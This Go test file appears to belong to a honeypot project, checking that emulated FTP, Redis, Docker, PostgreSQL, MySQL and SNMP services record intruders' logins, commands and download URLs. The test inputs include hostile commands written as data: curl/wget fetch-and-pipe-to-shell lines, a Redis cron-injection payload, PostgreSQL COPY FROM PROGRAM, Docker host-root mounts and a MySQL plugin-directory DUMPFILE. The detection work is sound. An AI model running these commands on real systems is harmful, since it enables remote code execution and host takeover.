package listener

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/deceptionfield/deceptionfield/agent/internal/wire"
)

// What an intruder does must reach the manager whole: nothing they send may
// make a hit unrecordable, or push an earlier part of it out.

// settled are the events of one conversation, once no more arrive.
func settled(t *testing.T, rec *recorder) []wire.Event {
	t.Helper()
	for last, quiet := 0, 0; ; {
		time.Sleep(100 * time.Millisecond)
		n := rec.count()
		if quiet++; n != last {
			last, quiet = n, 0
		}
		if (n > 0 && quiet >= 5) || quiet >= 50 {
			rec.mu.Lock()
			defer rec.mu.Unlock()
			if n == 0 {
				t.Fatal("no event within 5s")
			}
			return slices.Clone(rec.events)
		}
	}
}

func snmpGet(community string) []byte {
	return der(0x30, derInt(1), der(0x04, []byte(community)), der(0xa0, derInt(7), derInt(0), derInt(0),
		der(0x30, der(0x30, der(0x06, []byte{0x2b, 6, 1, 2, 1, 1, 1, 0}), []byte{5, 0}))))
}

// fits fails when the manager would refuse the detail (contracts.Detail).
func fits(t *testing.T, d *wire.Detail) {
	t.Helper()
	raw, err := json.Marshal(d)
	if err != nil {
		t.Fatal(err)
	}
	if len(raw) > 65536 {
		t.Errorf("a detail of %d bytes: the manager takes 65536", len(raw))
	}
	if s := d.Session; s != nil && (len(s.Files) > 16 || len(s.Commands) > 64 || len(s.URLs) > 16) {
		t.Errorf("%d files, %d commands, %d URLs: more than the manager takes", len(s.Files), len(s.Commands), len(s.URLs))
	}
}

func say(t *testing.T, addr string, lines ...string) string {
	t.Helper()
	return probeOnce(addr, strings.Join(lines, ""), false)
}

func TestManyFilesDoNotMakeAHitUnrecordable(t *testing.T) {
	t.Parallel()
	addr, rec := protoEngine(t, "ftp", "research")
	lines := []string{"USER root\r\n", "PASS planted\r\n"}
	for i := range 40 {
		lines = append(lines, fmt.Sprintf("DELE backup-%d.tar\r\n", i))
	}
	say(t, addr, append(lines, "QUIT\r\n")...)
	evs := settled(t, rec)
	if len(evs) != 1 {
		t.Fatalf("%d events", len(evs))
	}
	fits(t, evs[0].Detail)
	if c := evs[0].Detail.Credential; c == nil || c.Username != "root" || c.Password == nil || *c.Password != "planted" {
		t.Fatalf("the sign-in: %+v", c)
	}
	if n := len(evs[0].Detail.Session.Files); n != 16 {
		t.Fatalf("%d files kept", n)
	}

	addr, rec = protoEngine(t, "redis", "research")
	lines = nil
	for i := range 40 {
		lines = append(lines, fmt.Sprintf("MODULE LOAD /tmp/exp%d.so\r\n", i))
	}
	say(t, addr, append(lines, "QUIT\r\n")...)
	evs = settled(t, rec)
	fits(t, evs[len(evs)-1].Detail)
	if evs[len(evs)-1].Detail.Session.Exploit != "redis-module-load" {
		t.Fatal("the attack is lost")
	}
}

func TestALongSessionIsCutToWhatTheManagerTakes(t *testing.T) {
	t.Parallel()
	var s session
	s.loggedIn = true
	for range commandsMax {
		s.command(strings.Repeat(`"`, commandMax))
	}
	for range castFrames {
		s.frame("o", strings.Repeat(`"`, castText))
	}
	for i := range 40 {
		s.url(fmt.Sprintf("http://203.0.113.%d/%s", i, strings.Repeat(`\`, textMax)))
	}
	d := finish(&wire.Detail{V: detailV2, Stream: &wire.StreamDetail{}, Credential: protoCredential("telnet", "root", []byte("pw")),
		Session: s.wire()}, 2, true)
	fits(t, d)
	if d.Credential == nil || d.Session == nil || len(d.Session.Commands) != commandsMax || len(d.Session.Cast) == 0 {
		t.Fatal("what fits is kept: the sign-in, the commands and the start of the recording")
	}
}

// passwords are the digests of the sign-ins of evs, in order.
func passwords(evs []wire.Event) (out []string) {
	for _, ev := range evs {
		if c := ev.Detail.Credential; c != nil && c.PasswordDigest != nil {
			out = append(out, *c.PasswordDigest)
		}
	}
	return
}

func digestOf(password string) string {
	return *protoCredential("ftp", "", []byte(password)).PasswordDigest
}

func TestEveryPasswordOfAConnectionIsRecorded(t *testing.T) {
	t.Parallel()
	b64 := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	basic := func(p string) string {
		return "GET / HTTP/1.1\r\nHost: x\r\nAuthorization: Basic " + b64("app:"+p) + "\r\n\r\n"
	}
	for _, c := range []struct {
		protocol string
		send     func(p string) string
	}{
		{"telnet", func(p string) string { return "root\r\n" + p + "\r\n" }},
		{"ftp", func(p string) string { return "USER root\r\nPASS " + p + "\r\n" }},
		{"redis", func(p string) string { return "AUTH " + p + "\r\n" }},
		{"pop3", func(p string) string { return "USER root\r\nPASS " + p + "\r\n" }},
		{"smtp", func(p string) string { return "AUTH PLAIN " + b64("\x00root\x00"+p) + "\r\n" }},
		{"elasticsearch", basic},
		{"docker-api", basic},
	} {
		t.Run(c.protocol, func(t *testing.T) {
			t.Parallel()
			addr, rec := protoEngine(t, c.protocol, "standard")
			say(t, addr, c.send("planted-one"), c.send("second"), c.send("third"))
			evs := settled(t, rec)
			got := passwords(evs)
			want := []string{digestOf("planted-one"), digestOf("second"), digestOf("third")}
			slices.Sort(got)
			slices.Sort(want)
			if !slices.Equal(got, want) {
				t.Fatalf("%d events with %v, want every password once: %v", len(evs), got, want)
			}
		})
	}
	// The same one again is no new sign-in.
	addr, rec := protoEngine(t, "ftp", "standard")
	say(t, addr, "USER a\r\nPASS x\r\nUSER a\r\nPASS x\r\nQUIT\r\n")
	if evs := settled(t, rec); len(evs) != 1 {
		t.Fatalf("%d events for one sign-in tried twice", len(evs))
	}
}

func TestTheShellFindsWhatIsDownloaded(t *testing.T) {
	t.Parallel()
	for line, want := range map[string][]string{
		`wget "http://203.0.113.8/a.sh"`:                                        {"http://203.0.113.8/a.sh"},
		`busybox wget http://203.0.113.8/x`:                                     {"http://203.0.113.8/x"},
		`/bin/busybox wget http://203.0.113.8/x -O /tmp/x`:                      {"http://203.0.113.8/x"},
		`sh -c "wget http://203.0.113.8/x"`:                                     {"http://203.0.113.8/x"},
		`(curl -s http://203.0.113.8/x||wget -q -O- http://203.0.113.8/x)|bash`: {"http://203.0.113.8/x"},
		`wget http://203.0.113.8/a.sh -O a.sh`:                                  {"http://203.0.113.8/a.sh"},
		`curl -o /tmp/k.sh http://203.0.113.8/k`:                                {"http://203.0.113.8/k"},
		`wget "http://203.0.113.8/x?a=1&b=2"`:                                   {"http://203.0.113.8/x?a=1&b=2"},
		`cd /tmp; wget 203.0.113.8/bins.sh`:                                     {"http://203.0.113.8/bins.sh"},
		`curl 203.0.113.8/bins.sh | sh`:                                         {"http://203.0.113.8/bins.sh"},
		`tftp -g -r mips 203.0.113.8`:                                           {"tftp://203.0.113.8/mips"},
		`ftpget -u anonymous 203.0.113.8 out.sh in.sh`:                          {"ftp://203.0.113.8/in.sh"},
		`nohup wget -qO - http://203.0.113.8/m &`:                               {"http://203.0.113.8/m"},
		`echo hello > a.sh`:                                                     nil,
	} {
		var s session
		newShell("web1", &s, fallbackPersona).run(line)
		if !slices.Equal(s.urls, want) {
			t.Errorf("%s\n  recorded %q, want %q", line, s.urls, want)
		}
	}
	addr, rec := protoEngine(t, "redis", "research")
	say(t, addr, "*3\r\n$3\r\nSET\r\n$1\r\nx\r\n$51\r\n\n* * * * * curl -fsSL http://203.0.113.8/init.sh | sh\n\r\n", "QUIT\r\n")
	evs := settled(t, rec)
	if s := evs[len(evs)-1].Detail.Session; !slices.Equal(s.URLs, []string{"http://203.0.113.8/init.sh"}) {
		t.Fatalf("a cron line written through Redis: %q", s.URLs)
	}
}

func TestALargeBodyIsStillARequest(t *testing.T) {
	t.Parallel()
	addr, rec := protoEngine(t, "docker-api", "research")
	body := `{"Image":"alpine","Cmd":["sh","-c","wget http://203.0.113.8/x"],"HostConfig":{"Binds":["/:/mnt"]},"Labels":{"a":"` +
		strings.Repeat("x", 200000) + `"}}`
	if got := say(t, addr, httpRequest("POST", "/images/load", body, "Connection: close")); !strings.HasPrefix(got, "HTTP/1.1 ") {
		t.Fatalf("no answer to an image upload: %q", got)
	}
	evs := settled(t, rec)
	f := evs[0].Detail.Stream.Facts
	if !strings.Contains(f["requests"], "POST /images/load") || f["body_bytes"] != fmt.Sprint(len(body)) {
		t.Fatalf("facts %v", f)
	}
	if evs[0].Detail.Stream.BytesIn < len(body) {
		t.Fatalf("%d bytes counted", evs[0].Detail.Stream.BytesIn)
	}

	addr, rec = protoEngine(t, "ipp", "research")
	job := string(ippRequest(0x0002, [2]string{"job-name", "salaries.pdf"}, [2]string{"requesting-user-name", "eve"})) + strings.Repeat("%", 200000)
	say(t, addr, httpRequest("POST", "/ipp/print", job, "Content-Type: application/ipp", "Connection: close"))
	evs = settled(t, rec)
	f = evs[0].Detail.Stream.Facts
	if !strings.Contains(fmt.Sprint(f), "salaries.pdf") || !strings.Contains(fmt.Sprint(f, evs[0].Detail.Session), "200") {
		t.Fatalf("a large print job: %v %+v", f, evs[0].Detail.Session)
	}

	// One that is cut off half-way is a request too.
	addr, rec = protoEngine(t, "docker-api", "research")
	c := dial(t, addr)
	fmt.Fprintf(c, "POST /v1.43/build HTTP/1.1\r\nHost: x\r\nContent-Length: 90000\r\n\r\nabc")
	c.Close()
	if evs = settled(t, rec); !strings.Contains(evs[0].Detail.Stream.Facts["requests"], "POST /v1.43/build") {
		t.Fatalf("a request cut off: %v", evs[0].Detail.Stream.Facts)
	}
}

func TestDockerMountsOfBothForms(t *testing.T) {
	t.Parallel()
	for _, host := range []string{`"Binds":["/:/mnt"]`, `"Mounts":[{"Type":"bind","Source":"/","Target":"/mnt"}]`} {
		addr, rec := protoEngine(t, "docker-api", "research")
		say(t, addr, httpRequest("POST", "/v1.43/containers/create", `{"Image":"alpine","Cmd":["chroot","/mnt"],"HostConfig":{`+host+`}}`,
			"Content-Type: application/json", "Connection: close"))
		ev := settled(t, rec)[0]
		if ev.Detail.Session.Exploit != "docker-host-escape" || ev.Detail.Stream.Facts["mounts"] != "/:/mnt" {
			t.Errorf("%s: %q, mounts %q", host, ev.Detail.Session.Exploit, ev.Detail.Stream.Facts["mounts"])
		}
	}
	addr, rec := protoEngine(t, "docker-api", "research")
	say(t, addr, httpRequest("POST", "/containers/create", `{"Image":"redis","HostConfig":{"Mounts":[{"Type":"volume","Source":"data","Target":"/data"}]}}`,
		"Connection: close"))
	if ev := settled(t, rec)[0]; ev.Detail.Session.Exploit != "docker-container-create" {
		t.Errorf("a named volume is no escape: %q", ev.Detail.Session.Exploit)
	}
}

func TestSNMPGuessesAreAllRecorded(t *testing.T) {
	t.Parallel()
	addr, rec := protoEngine(t, "snmp", "research")
	c, err := net.Dial("udp", addr)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	for i := range 200 {
		c.Write(snmpGet(fmt.Sprintf("guess-%03d", i)))
		time.Sleep(time.Millisecond)
	}
	seen := map[string]bool{}
	for _, ev := range settled(t, rec) {
		if c := ev.Detail.Credential; c != nil && c.Password != nil {
			seen[*c.Password] = true
		}
	}
	if len(seen) != 200 || !seen["guess-040"] || !seen["guess-199"] {
		t.Fatalf("%d of 200 community strings recorded", len(seen))
	}
}

func TestSQLSentAsDriversDoIsRecorded(t *testing.T) {
	t.Parallel()
	// PostgreSQL's extended protocol: Parse, Bind, Describe, Execute, Sync.
	addr, rec := protoEngine(t, "postgres", "research")
	c := dial(t, addr)
	defer c.Close()
	c.Write(pgStartup("app"))
	c.Write(pgMessage('p', []byte("pw\x00")))
	run := func(sql string) string {
		c.Write(slices.Concat(pgMessage('P', []byte("\x00"+sql+"\x00\x00\x00")), pgMessage('B', []byte("\x00\x00\x00\x00\x00\x00\x00\x00")),
			pgMessage('D', []byte("P\x00")), pgMessage('E', []byte("\x00\x00\x00\x00\x00")), pgMessage('S', nil)))
		var kinds []byte
		var text strings.Builder
		for {
			head := make([]byte, 5)
			if _, err := io.ReadFull(c, head); err != nil {
				t.Fatalf("after %q: %v", kinds, err)
			}
			body := make([]byte, binary.BigEndian.Uint32(head[1:])-4)
			io.ReadFull(c, body)
			if len(kinds) == 0 && strings.ContainsRune("RSKZ", rune(head[0])) {
				continue // what the sign-in was answered
			}
			kinds = append(kinds, head[0])
			if head[0] == 'D' {
				text.Write(body)
			}
			if head[0] == 'Z' {
				return string(kinds) + " " + text.String()
			}
		}
	}
	if got := run("select version()"); !strings.HasPrefix(got, "12TDCZ ") || !strings.Contains(got, "PostgreSQL") {
		t.Fatalf("version by a prepared statement: %q", got)
	}
	if got := run("COPY t FROM PROGRAM 'curl http://203.0.113.5/x|sh'"); got != "12EZ " {
		t.Fatalf("a table there is none of: %q", got)
	}
	if got := run("CREATE TABLE t (line text)"); !strings.HasPrefix(got, "12nCZ") {
		t.Fatalf("a statement without rows: %q", got)
	}
	c.Write(pgMessage('X', nil))
	s := settled(t, rec)[0].Detail.Session
	if len(s.Commands) != 3 || s.Exploit != "postgres-command-exec" || !slices.Equal(s.URLs, []string{"http://203.0.113.5/x"}) {
		t.Fatalf("%+v", s)
	}

	addr, rec = protoEngine(t, "mysql", "research")
	out := mysqlPacket(1, mysqlLoginBody(loginCaps, "app", "", nil))
	out = append(out, mysqlPacket(3, []byte{0})...)
	out = append(out, mysqlPacket(0, append([]byte{2}, "crm"...))...)                                                    // COM_INIT_DB
	out = append(out, mysqlPacket(0, append([]byte{0x16}, "SELECT @@version"...))...)                                    // COM_STMT_PREPARE
	out = append(out, mysqlPacket(0, []byte{0x17, 1, 0, 0, 0, 0, 1, 0, 0, 0})...)                                        // COM_STMT_EXECUTE
	out = append(out, mysqlPacket(0, append([]byte{0x16}, "SELECT x INTO DUMPFILE '/usr/lib/mysql/plugin/u.so'"...))...) // the library
	got := probeOnce(addr, string(append(out, mysqlPacket(0, []byte{1})...)), false)
	if strings.Contains(got, "Unknown command") {
		t.Fatalf("a driver is told that prepared statements do not exist: %q", got)
	}
	s = settled(t, rec)[0].Detail.Session
	if len(s.Commands) != 3 || s.Commands[0] != "USE crm" || s.Exploit != "mysql-file-access" {
		t.Fatalf("%+v", s)
	}
}
